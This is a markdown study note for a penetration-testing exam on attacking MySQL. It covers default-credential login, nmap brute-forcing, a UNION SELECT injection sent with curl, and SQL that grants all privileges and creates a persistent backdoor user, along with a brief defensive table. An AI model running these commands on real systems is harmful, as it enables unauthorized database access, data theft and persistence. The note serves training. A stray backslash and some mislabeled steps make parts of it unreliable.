```markdown
---
tags:
  - cpts
  - penetration-testing
  - mysql
date: "{{DATE}}"
status: complete
difficulty: easy
---

# MySQL - Port 3306, Default Credentials, SQL Injection

> **🎯 Objective:** Identify and exploit default credentials and SQL injection vulnerabilities in a MySQL database.

---

## 📋 Overview

MySQL is a widely used relational database management system. Common security issues include the use of default credentials and SQL injection vulnerabilities.

**Key Concepts:**
- Default credentials
- SQL injection
- Enumeration techniques

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -p 3306 --script=mysql-brute <TARGET_IP>
```

### Service-Specific Enumeration
```bash
mysql -u root -h <TARGET_IP> -p
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `credentials.xml` | Default credentials |
| `web.config` / `config.php` | DB connection strings |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Default credentials used | Unauthorized access to database | High |
| SQL injection vulnerability | Data exfiltration, privilege escalation | Critical |

### Misconfiguration Checklist
- [ ] Default credentials in use
- [ ] No input validation for SQL queries
- [ ] Insecure error handling

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Default Credentials
```bash
mysql -u root -h <TARGET_IP> -p'root'
```

### Attack Vector 2: SQL Injection
```bash
curl "http://<TARGET_IP>/search.php?query=1%20UNION%20SELECT%20password%20FROM%20users"
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
mysql -u root -h <TARGET_IP> -p'root'
\GRANT ALL PRIVILEGES ON *.* TO 'admin'@'%';
```

### Persistence & Lateral Movement
```bash
mysql -u admin -h <TARGET_IP> -p'password'
CREATE USER 'persistent_user'@'%' IDENTIFIED BY 'secure_password';
GRANT REPLICATION SLAVE ON *.* TO 'persistent_user'@'%';
```

---

## 🗺️ Exam Mental Model

```text
MySQL Security Issues
- Default Credentials: Use of default credentials (root/root)
- SQL Injection: Lack of input validation and error handling
  - UNION SELECT for data exfiltration
  - GRANT ALL PRIVILEGES for privilege escalation
```

> [!SUCCESS] MySQL Rule of Thumb
> Always check for default credentials and validate user inputs to prevent SQL injection.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| Default Credentials | Monitor failed login attempts | Use strong, unique passwords |
| SQL Injection | Enable WAF rules | Implement input validation |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Check for default credentials in MySQL.
> 2. Validate user inputs to prevent SQL injection.
> 3. Monitor and secure database access.

---

## 🔗 Related Topics

- [[SQL Injection]]
- [[Default Credentials]]
- [[Database Security]]

---

## 🧪 Practice

- [ ] HTB Room: MySQL
- [ ] CTF Challenge: SQL Injection
- [ ] Reproduce exploit manually without tools
```